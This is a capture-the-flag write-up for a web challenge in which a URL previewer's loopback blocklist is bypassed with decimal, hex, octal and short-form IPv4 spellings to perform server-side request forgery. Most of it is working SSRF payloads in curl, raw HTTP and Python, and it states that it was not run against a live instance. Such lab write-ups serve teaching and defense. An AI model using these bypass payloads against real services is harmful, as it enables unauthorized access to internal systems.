# Decimal Loopback — Solution

| | |
|---|---|
| **Category** | Web |
| **Points** | 450 |
| **Type** | DynamicContainer (isolated HTTP service, internal port 8080) |
| **Status** | 📝 **Not run against a live instance.** The briefing pins down the endpoint, body format and internal target, so the payload below follows directly from it. |
| **Files** | `pcc-040-decimal-loopback/briefing.txt`; helper: `exploit.py` |

## Flag

**Not obtained.** The instance flag has the form `PCC{` + 64 uppercase hex + `}`.

---

## Vulnerability / Concept

**SSRF (Server-Side Request Forgery) with a loopback-filter bypass.** The briefing says:

> A URL previewer blocks familiar loopback spellings. Its resolver accepts other IPv4 representations.
> `POST /preview-url` JSON `url`. The internal endpoint is `http://127.0.0.1/internal`. No external network calls are made.

The previewer fetches any URL you give it. To stop people reaching internal services, it blocklists the **strings** `127.0.0.1`, `localhost` and similar. However, the code that **resolves** the host follows the classic `inet_aton` rules, under which an IPv4 address can be written in many ways:

| Spelling | Why it equals 127.0.0.1 |
|---|---|
| `2130706433` | one 32-bit decimal integer: 127·2²⁴ + 0·2¹⁶ + 0·2⁸ + 1 = 2130706433 |
| `0x7f000001` | the same integer in hex |
| `017700000001` | the same integer in octal |
| `0177.0.0.1` | octal first octet |
| `0x7f.0.0.1` | hex first octet |
| `127.1` | short form: the last part fills the remaining 24 bits |
| `127.0.1` | short form: the last part fills the remaining 16 bits |

A string blocklist does not match any of these, but the resolver turns them all into `127.0.0.1`. The previewer then fetches the internal endpoint for us and returns its body.

---

## Step-by-step Procedure

### 0. Reach the instance

```bash
python D:/buraq-ctf/_platform/ctf.py @m21 proxy <ENTRY_ID> 8080
BASE=http://127.0.0.1:8080
```

### 1. Confirm the filter (control)

```bash
curl -s -X POST $BASE/preview-url -H 'Content-Type: application/json' \
     -d '{"url":"http://127.0.0.1/internal"}'
# expected: an error such as "blocked" / "loopback not allowed"
curl -s -X POST $BASE/preview-url -H 'Content-Type: application/json' \
     -d '{"url":"http://localhost/internal"}'
# expected: blocked as well
```

### 2. Compute the decimal form of 127.0.0.1

```bash
python -c "import ipaddress; print(int(ipaddress.IPv4Address('127.0.0.1')))"
# 2130706433
```

### 3. Send the decimal-IP URL

```bash
curl -s -X POST $BASE/preview-url -H 'Content-Type: application/json' \
     -d '{"url":"http://2130706433/internal"}'
```

The previewer resolves `2130706433` to `127.0.0.1`, requests `/internal`, and returns the preview containing the `PCC{...}` receipt.

### 4. If the decimal form is also blocked, try the other spellings

```bash
for u in http://0x7f000001/internal http://017700000001/internal http://0177.0.0.1/internal \
         http://0x7f.0.0.1/internal http://127.1/internal http://127.0.1/internal; do
  echo "== $u"
  curl -s -X POST $BASE/preview-url -H 'Content-Type: application/json' -d "{\"url\":\"$u\"}"
  echo
done
```

The briefing only mentions *other IPv4 representations*, so IPv6 forms like `[::1]` are not needed and may not be supported.

---

## Key Insight

The filter and the resolver disagree about what an IP address looks like. The filter compares **text**. The resolver parses **numbers**, and to it `2130706433` *is* `127.0.0.1`. Validate the resolved address, not the string.

---

## Payload / Commands

### The payload

```http
POST /preview-url HTTP/1.1
Host: <instance>
Content-Type: application/json

{"url": "http://2130706433/internal"}
```

### curl

```bash
curl -s -X POST $BASE/preview-url -H 'Content-Type: application/json' \
     -d '{"url":"http://2130706433/internal"}'
```

### Python (stdlib)

```python
import json, urllib.request
req = urllib.request.Request("http://127.0.0.1:8080/preview-url",
                             json.dumps({"url": "http://2130706433/internal"}).encode(),
                             {"Content-Type": "application/json"})
print(urllib.request.urlopen(req, timeout=10).read().decode())
```

`exploit.py <BASE>` tries eight loopback spellings, starting with the decimal form, and stops at the first response that contains `PCC{` or `TAS{`.

---

## Verification

1. **Control vs exploit:** `http://127.0.0.1/internal` is blocked, while `http://2130706433/internal` returns the internal page. The only difference is the spelling of the same address.
2. **Math check:** `python -c "import socket; print(socket.inet_ntoa((2130706433).to_bytes(4,'big')))"` prints `127.0.0.1`.
3. **Flag format:**
   ```bash
   curl -s -X POST $BASE/preview-url -H 'Content-Type: application/json' \
        -d '{"url":"http://2130706433/internal"}' | grep -oE 'PCC\{[0-9A-F]{64}\}'
   ```
